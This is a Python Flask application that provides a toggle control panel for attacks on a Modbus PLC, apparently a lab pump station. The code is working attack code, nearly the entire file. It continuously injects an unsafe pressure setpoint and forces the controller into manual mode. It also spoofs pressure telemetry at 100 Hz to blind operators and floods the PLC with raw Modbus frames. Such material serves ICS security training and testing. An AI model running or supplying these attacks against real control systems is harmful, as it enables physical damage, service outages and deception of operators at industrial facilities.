import os
import time
import json
import logging
import socket
import threading
from flask import Flask, render_template_string, request, jsonify
from pymodbus.client import ModbusTcpClient

# Configure logging
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s"
)

# Suppress internal pymodbus framing error logs (e.g. protocol id mismatches during DoS)
logging.getLogger("pymodbus").setLevel(logging.CRITICAL)

# Container Environment Configurations
PLC_HOST = os.environ.get("PLC_HOST", "pump-station-openplc")
PLC_PORT = int(os.environ.get("PLC_PORT", 502))
HTTP_PORT = int(os.environ.get("HTTP_PORT", 5000))

# OpenPLC Modbus Register Mapping
HR_DISCH_PRESS = 0       # HMI Discharge Pressure Telemetry (Scaled x10)
HR_SETPOINT_PRESS = 1024  # HMI Discharge Pressure Setpoint (Scaled x10)
HR_CMD_MODE = 1030        # Operating Mode (1 = Auto, 2 = Manual)

# Threading & Attack State Control
attack_flags = {
    "1": False,  # Attack 1: Setpoint Tampering (T0836)
    "2": False,  # Attack 2: Mode Hijack (T0858)
    "3": False,  # Attack 3: Telemetry Spoofing (T0856)
    "9": False   # Attack 9: Traffic Flooding (T0814)
}

attack_status_msg = {
    "1": "Stopped",
    "2": "Stopped",
    "3": "Stopped",
    "9": "Stopped"
}

state_lock = threading.Lock()

# ----------------------------------------------------------------------------
# Background Worker Functions (Continuous / Recursive Attack Loops)
# ----------------------------------------------------------------------------

def loop_attack_1(target_setpoint_psi=175.0, interval=1.0):
    """Attack 1: Continuously injects target setpoint (175.0 psi) into HR 1024."""
    scaled_setpoint = int(target_setpoint_psi * 10)
    logging.info(f"[ATTACK-1 STARTED] Target={target_setpoint_psi} psi (HR {HR_SETPOINT_PRESS})")
    
    while True:
        with state_lock:
            if not attack_flags["1"]:
                break
        try:
            client = ModbusTcpClient(PLC_HOST, port=PLC_PORT, timeout=2)
            if client.connect():
                wr = client.write_register(address=HR_SETPOINT_PRESS, value=scaled_setpoint)
                if not wr.isError():
                    with state_lock:
                        attack_status_msg["1"] = f"Active - Injecting {target_setpoint_psi} psi"
                else:
                    with state_lock:
                        attack_status_msg["1"] = f"Error writing Modbus register"
                client.close()
            else:
                with state_lock:
                    attack_status_msg["1"] = f"Connection failed to {PLC_HOST}:{PLC_PORT}"
        except Exception as e:
            with state_lock:
                attack_status_msg["1"] = f"Exception: {e}"

        time.sleep(interval)

    logging.info("[ATTACK-1 TERMINATED]")
    with state_lock:
        attack_status_msg["1"] = "Stopped"


def loop_attack_2(mode_val=2, interval=1.0):
    """Attack 2: Continuously forces Operating Mode to Manual (2) in HR 1030."""
    logging.info(f"[ATTACK-2 STARTED] Forcing Manual Mode (value={mode_val}) in HR {HR_CMD_MODE}")
    
    while True:
        with state_lock:
            if not attack_flags["2"]:
                break
        try:
            client = ModbusTcpClient(PLC_HOST, port=PLC_PORT, timeout=2)
            if client.connect():
                wr = client.write_register(address=HR_CMD_MODE, value=mode_val)
                if not wr.isError():
                    with state_lock:
                        attack_status_msg["2"] = "Active - Forced Manual Mode (2)"
                else:
                    with state_lock:
                        attack_status_msg["2"] = "Error writing Modbus register"
                client.close()
            else:
                with state_lock:
                    attack_status_msg["2"] = f"Connection failed to {PLC_HOST}:{PLC_PORT}"
        except Exception as e:
            with state_lock:
                attack_status_msg["2"] = f"Exception: {e}"

        time.sleep(interval)

    logging.info("[ATTACK-2 TERMINATED]")
    with state_lock:
        attack_status_msg["2"] = "Stopped"


def _attack_3_worker_thread(worker_id, scaled_spoof):
    """Sub-worker for Attack 3 to blast spoofed telemetry over persistent socket at high frequency."""
    client = None
    while True:
        with state_lock:
            if not attack_flags["3"]:
                break
        try:
            if client is None or not client.is_socket_open():
                client = ModbusTcpClient(PLC_HOST, port=PLC_PORT, timeout=1)
                if not client.connect():
                    time.sleep(0.2)
                    continue

            wr = client.write_register(address=HR_DISCH_PRESS, value=scaled_spoof)
            if wr.isError():
                client.close()
                client = None
        except Exception:
            if client:
                client.close()
            client = None
            time.sleep(0.1)
            
        time.sleep(0.01)  # 100 Hz per worker thread

    if client:
        client.close()


def loop_attack_3(spoof_psi=120.0, num_workers=4):
    """Attack 3: High-frequency multi-threaded telemetry spoofing to override PLC scan updates."""
    scaled_spoof = int(spoof_psi * 10)
    logging.info(f"[ATTACK-3 STARTED] High-Frequency Telemetry Spoofing ({num_workers} parallel workers @ 100 Hz)")
    
    workers = []
    for wid in range(num_workers):
        t = threading.Thread(target=_attack_3_worker_thread, args=(wid, scaled_spoof), daemon=True)
        t.start()
        workers.append(t)

    while True:
        with state_lock:
            if not attack_flags["3"]:
                break
            attack_status_msg["3"] = f"ACTIVE (100Hz Multi-Worker) - Overriding HR 0 with {spoof_psi} psi"
        time.sleep(0.5)

    for t in workers:
        t.join(timeout=1.0)
        
    logging.info("[ATTACK-3 TERMINATED]")
    with state_lock:
        attack_status_msg["3"] = "Stopped"


def _attack_9_raw_socket_flood_worker(worker_id):
    """
    Sub-worker thread for Attack 9: High-Density Raw Socket Flooding.
    Uses raw TCP sockets to blast raw Modbus TCP frames directly.
    Bypasses pymodbus frame parsing, preventing transaction ID / protocol ID mismatch errors.
    """
    # Raw Modbus TCP MBAP Request Frame: Read Holding Registers 0..10 (12 bytes)
    # [Transaction ID: 0x0001] [Protocol ID: 0x0000] [Length: 0x0006] [Unit ID: 0x01] [FC: 0x03] [Addr: 0x0000] [Count: 0x000A]
    RAW_MODBUS_READ_FRAME = b"\x00\x01\x00\x00\x00\x06\x01\x03\x00\x00\x00\x0a"
    
    while True:
        with state_lock:
            if not attack_flags["9"]:
                break
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            s.connect((PLC_HOST, PLC_PORT))
            
            # Fire rapid raw frames without waiting to parse responses
            for _ in range(50):
                with state_lock:
                    if not attack_flags["9"]:
                        break
                s.sendall(RAW_MODBUS_READ_FRAME)
                time.sleep(0.001)
                
            time.sleep(0.02)
            s.close()
        except Exception:
            time.sleep(0.1)


def loop_attack_9(num_workers=30):
    """Attack 9: Raw Socket Modbus Flood & Denial of Service (DoS - T0814)."""
    logging.info(f"[ATTACK-9 STARTED] Raw Socket Modbus Flood ({num_workers} high-density worker threads)")
    
    workers = []
    for wid in range(num_workers):
        t = threading.Thread(target=_attack_9_raw_socket_flood_worker, args=(wid,), daemon=True)
        t.start()
        workers.append(t)

    while True:
        with state_lock:
            if not attack_flags["9"]:
                break
            attack_status_msg["9"] = f"ACTIVE (Raw Socket Flood) - Saturated port {PLC_PORT} with {num_workers} threads"
        time.sleep(0.5)

    for t in workers:
        t.join(timeout=1.0)
        
    logging.info("[ATTACK-9 TERMINATED]")
    with state_lock:
        attack_status_msg["9"] = "Stopped"

# ----------------------------------------------------------------------------
# Flask Control UI HTML Template
# ----------------------------------------------------------------------------

app = Flask(__name__)

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>OT Adversary Toggle Control UI</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #0f172a; color: #f8fafc; padding: 20px; margin: 0; }
        .container { max-width: 900px; margin: 0 auto; background: #1e293b; padding: 30px; border-radius: 12px; box-shadow: 0 10px 25px rgba(0,0,0,0.5); }
        .header { display: flex; justify-content: space-between; align-items: center; border-bottom: 2px solid #334155; padding-bottom: 15px; margin-bottom: 25px; }
        h1 { color: #38bdf8; margin: 0; font-size: 24px; }
        .global-stop { background: #dc2626; color: white; border: none; padding: 10px 20px; font-weight: bold; border-radius: 6px; cursor: pointer; transition: 0.2s; }
        .global-stop:hover { background: #b91c1c; }
        
        .card { background: #334155; padding: 20px; border-radius: 10px; margin-bottom: 20px; border-left: 6px solid #64748b; transition: 0.3s; }
        .card.active { border-left-color: #ef4444; background: #1e293b; box-shadow: 0 0 15px rgba(239, 68, 68, 0.2); }
        .card-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 10px; }
        .card h3 { margin: 0; color: #f43f5e; font-size: 18px; }
        
        .badge { font-size: 12px; font-weight: bold; padding: 4px 10px; border-radius: 20px; text-transform: uppercase; }
        .badge-off { background: #475569; color: #cbd5e1; }
        .badge-on { background: #ef4444; color: white; animation: pulse 1.5s infinite; }
        
        @keyframes pulse {
            0% { opacity: 1; }
            50% { opacity: 0.6; }
            100% { opacity: 1; }
        }

        .btn-group { display: flex; gap: 12px; margin-top: 15px; }
        .btn-start { background: #22c55e; color: white; border: none; padding: 10px 20px; font-weight: bold; border-radius: 6px; cursor: pointer; flex: 1; transition: 0.2s; }
        .btn-start:hover { background: #16a34a; }
        .btn-stop { background: #ef4444; color: white; border: none; padding: 10px 20px; font-weight: bold; border-radius: 6px; cursor: pointer; flex: 1; transition: 0.2s; }
        .btn-stop:hover { background: #dc2626; }
        .btn-start:disabled, .btn-stop:disabled { opacity: 0.4; cursor: not-allowed; }

        .status-text { font-family: monospace; font-size: 13px; color: #38bdf8; margin-top: 8px; }
        .info { color: #94a3b8; font-size: 14px; margin-bottom: 20px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div>
                <h1>⚡ OT Adversary Recursive Toggle Control UI</h1>
                <p class="info" style="margin:5px 0 0 0;">Target PLC: <strong>{{ plc_host }}:{{ plc_port }}</strong></p>
            </div>
            <form action="/stop_all" method="POST">
                <button type="submit" class="global-stop">⏹ EMERGENCY STOP ALL</button>
            </form>
        </div>

        <!-- Attack 1 Card -->
        <div class="card {% if flags['1'] %}active{% endif %}">
            <div class="card-header">
                <h3>Attack 1: Setpoint Injection (MITRE T0836)</h3>
                <span class="badge {% if flags['1'] %}badge-on{% else %}badge-off{% endif %}">
                    {% if flags['1'] %}RUNNING (RECURSIVE){% else %}INACTIVE{% endif %}
                </span>
            </div>
            <p style="margin: 5px 0; color: #cbd5e1; font-size: 14px;">Continuously overwrites Holding Register 1024 with an unsafe pressure target (175.0 psi).</p>
            <div class="status-text">Status: {{ status['1'] }}</div>
            <div class="btn-group">
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="1">
                    <input type="hidden" name="action" value="start">
                    <button type="submit" class="btn-start" {% if flags['1'] %}disabled{% endif %}>▶ Start Attack (Toggle ON)</button>
                </form>
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="1">
                    <input type="hidden" name="action" value="stop">
                    <button type="submit" class="btn-stop" {% if not flags['1'] %}disabled{% endif %}>⏹ Stop Attack (Toggle OFF)</button>
                </form>
            </div>
        </div>

        <!-- Attack 2 Card -->
        <div class="card {% if flags['2'] %}active{% endif %}">
            <div class="card-header">
                <h3>Attack 2: Auto-to-Manual Mode Hijack (MITRE T0858)</h3>
                <span class="badge {% if flags['2'] %}badge-on{% else %}badge-off{% endif %}">
                    {% if flags['2'] %}RUNNING (RECURSIVE){% else %}INACTIVE{% endif %}
                </span>
            </div>
            <p style="margin: 5px 0; color: #cbd5e1; font-size: 14px;">Continuously forces Holding Register 1030 (CMD_MODE) to 2 (Manual Mode) to disable auto lead/lag pump control.</p>
            <div class="status-text">Status: {{ status['2'] }}</div>
            <div class="btn-group">
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="2">
                    <input type="hidden" name="action" value="start">
                    <button type="submit" class="btn-start" {% if flags['2'] %}disabled{% endif %}>▶ Start Attack (Toggle ON)</button>
                </form>
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="2">
                    <input type="hidden" name="action" value="stop">
                    <button type="submit" class="btn-stop" {% if not flags['2'] %}disabled{% endif %}>⏹ Stop Attack (Toggle OFF)</button>
                </form>
            </div>
        </div>

        <!-- Attack 3 Card -->
        <div class="card {% if flags['3'] %}active{% endif %}">
            <div class="card-header">
                <h3>Attack 3: Telemetry Spoofing / Blindfold (MITRE T0856)</h3>
                <span class="badge {% if flags['3'] %}badge-on{% else %}badge-off{% endif %}">
                    {% if flags['3'] %}RUNNING (RECURSIVE){% else %}INACTIVE{% endif %}
                </span>
            </div>
            <p style="margin: 5px 0; color: #cbd5e1; font-size: 14px;">Continuously overwrites Discharge Pressure Register 0 at high frequency (100 Hz) with a fake reading (120.0 psi) to blind HMIs & ADT.</p>
            <div class="status-text">Status: {{ status['3'] }}</div>
            <div class="btn-group">
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="3">
                    <input type="hidden" name="action" value="start">
                    <button type="submit" class="btn-start" {% if flags['3'] %}disabled{% endif %}>▶ Start Attack (Toggle ON)</button>
                </form>
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="3">
                    <input type="hidden" name="action" value="stop">
                    <button type="submit" class="btn-stop" {% if not flags['3'] %}disabled{% endif %}>⏹ Stop Attack (Toggle OFF)</button>
                </form>
            </div>
        </div>

        <!-- Attack 9 Card -->
        <div class="card {% if flags['9'] %}active{% endif %}">
            <div class="card-header">
                <h3>Attack 9: Modbus Traffic Flooding (MITRE T0814)</h3>
                <span class="badge {% if flags['9'] %}badge-on{% else %}badge-off{% endif %}">
                    {% if flags['9'] %}RUNNING (RECURSIVE){% else %}INACTIVE{% endif %}
                </span>
            </div>
            <p style="margin: 5px 0; color: #cbd5e1; font-size: 14px;">Fires high-density raw TCP socket Modbus queries to saturate controller socket threads.</p>
            <div class="status-text">Status: {{ status['9'] }}</div>
            <div class="btn-group">
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="9">
                    <input type="hidden" name="action" value="start">
                    <button type="submit" class="btn-start" {% if flags['9'] %}disabled{% endif %}>▶ Start Attack (Toggle ON)</button>
                </form>
                <form action="/toggle" method="POST" style="flex:1;">
                    <input type="hidden" name="attack" value="9">
                    <input type="hidden" name="action" value="stop">
                    <button type="submit" class="btn-stop" {% if not flags['9'] %}disabled{% endif %}>⏹ Stop Attack (Toggle OFF)</button>
                </form>
            </div>
        </div>

    </div>
</body>
</html>
"""

@app.route("/", methods=["GET"])
def index():
    with state_lock:
        flags_copy = dict(attack_flags)
        status_copy = dict(attack_status_msg)
    return render_template_string(
        HTML_TEMPLATE,
        plc_host=PLC_HOST,
        plc_port=PLC_PORT,
        flags=flags_copy,
        status=status_copy
    )

@app.route("/toggle", methods=["POST"])
def toggle():
    attack_id = request.form.get("attack") or request.args.get("attack")
    action = request.form.get("action") or request.args.get("action")

    if attack_id in attack_flags:
        if action == "start":
            with state_lock:
                already_active = attack_flags[attack_id]
                attack_flags[attack_id] = True
                attack_status_msg[attack_id] = "Starting background recursive loop..."
            
            if not already_active:
                if attack_id == "1":
                    threading.Thread(target=loop_attack_1, name="Worker-Attack-1", daemon=True).start()
                elif attack_id == "2":
                    threading.Thread(target=loop_attack_2, name="Worker-Attack-2", daemon=True).start()
                elif attack_id == "3":
                    threading.Thread(target=loop_attack_3, name="Worker-Attack-3", daemon=True).start()
                elif attack_id == "9":
                    threading.Thread(target=loop_attack_9, name="Worker-Attack-9", daemon=True).start()

        elif action == "stop":
            with state_lock:
                attack_flags[attack_id] = False
                attack_status_msg[attack_id] = "Stopping loop..."

    with state_lock:
        flags_copy = dict(attack_flags)
        status_copy = dict(attack_status_msg)

    return render_template_string(
        HTML_TEMPLATE,
        plc_host=PLC_HOST,
        plc_port=PLC_PORT,
        flags=flags_copy,
        status=status_copy
    )

@app.route("/stop_all", methods=["POST"])
def stop_all():
    with state_lock:
        for k in attack_flags:
            attack_flags[k] = False
            attack_status_msg[k] = "Stopped"

    with state_lock:
        flags_copy = dict(attack_flags)
        status_copy = dict(attack_status_msg)

    return render_template_string(
        HTML_TEMPLATE,
        plc_host=PLC_HOST,
        plc_port=PLC_PORT,
        flags=flags_copy,
        status=status_copy
    )

@app.route("/api/status", methods=["GET"])
def api_status():
    with state_lock:
        return jsonify({
            "plc_host": PLC_HOST,
            "plc_port": PLC_PORT,
            "active_flags": attack_flags,
            "status_messages": attack_status_msg
        })

if __name__ == "__main__":
    logging.info("Starting OT Adversary Toggle Control UI (v6 Raw Socket Flood)...")
    app.run(host="0.0.0.0", port=HTTP_PORT, debug=False)
